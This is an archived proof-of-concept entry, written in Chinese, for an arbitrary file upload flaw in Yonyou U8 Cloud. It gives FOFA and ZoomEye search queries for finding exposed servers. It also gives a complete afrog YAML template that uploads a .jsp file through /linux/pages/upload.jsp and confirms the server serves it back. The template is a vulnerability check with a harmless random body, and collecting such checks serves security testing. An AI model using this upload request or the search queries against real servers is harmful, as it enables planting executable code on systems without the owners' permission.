---
title: 'yonyou-u8-cloud-fileupload: 用友U8 Cloud upload任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友U8 Cloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u8-cloud-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/ZZebD0sg8bsMmKbzZX6yXQ5ty7H-kg29xpUTN696MBnINd0cipizbfe_g_QWb8Rc-Siukq0_elRxTGoNoeMNAdFZNu4tjk-BJh6EDlPX6yLoFuaIzpjs
references:
- https://github.com/izj007/wechat/blob/main/articles/%5B%E5%BC%A5%E5%A4%A9%E5%AE%89%E5%85%A8%E5%AE%9E%E9%AA%8C%E5%AE%A4%5D-2023-10-26-%E3%80%90%E6%88%90%E5%8A%9F%E5%A4%8D%E7%8E%B0%E3%80%91%E7%94%A8%E5%8F%8BU8-Cloud%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-U8-cloud-upload.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_34780861/article/details/137263288
- https://www.cnblogs.com/pursue-security/p/17793738.html
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%20upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2142995.html
- https://www.ufida168.com/case_detail/3325.html
- https://www.cnblogs.com/pursue-security/p/17685037.html
---

# yonyou-u8-cloud-fileupload: 用友U8 Cloud upload任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZZebD0sg8bsMmKbzZX6yXQ5ty7H-kg29xpUTN696MBnINd0cipizbfe_g_QWb8Rc-Siukq0_elRxTGoNoeMNAdFZNu4tjk-BJh6EDlPX6yLoFuaIzpjs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友U8 Cloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FOFA: app="用友-U8-Cloud"ZoomEye: app:"用友-U8-Cloud"

## PoC

```yaml
id: yonyou-u8-cloud-fileupload

info:
  name: 用友U8 Cloud upload任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    FOFA: app="用友-U8-Cloud"
    ZoomEye: app:"用友-U8-Cloud"
  tags: yonyou,u8,fileupload
  created: 2023/10/25

set:
  randstr: randomLowercase(6)
  randbody: randomLowercase(32)
rules:
  r0:
    request:
      method: POST
      path: /linux/pages/upload.jsp
      headers:
        filename: "{{randstr}}.jsp"
      body: "{{randbody}}"
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /linux/{{randstr}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-u8-cloud-fileupload-用友u8-cloud-upload任意文件上传.yaml`](../../pocs/2025/2025_yonyou-u8-cloud-fileupload-用友u8-cloud-upload任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u8-cloud-fileupload.yaml
- https://github.com/izj007/wechat/blob/main/articles/%5B%E5%BC%A5%E5%A4%A9%E5%AE%89%E5%85%A8%E5%AE%9E%E9%AA%8C%E5%AE%A4%5D-2023-10-26-%E3%80%90%E6%88%90%E5%8A%9F%E5%A4%8D%E7%8E%B0%E3%80%91%E7%94%A8%E5%8F%8BU8-Cloud%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-U8-cloud-upload.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_34780861/article/details/137263288
- https://www.cnblogs.com/pursue-security/p/17793738.html
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%20upload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2142995.html
- https://www.ufida168.com/case_detail/3325.html
- https://www.cnblogs.com/pursue-security/p/17685037.html
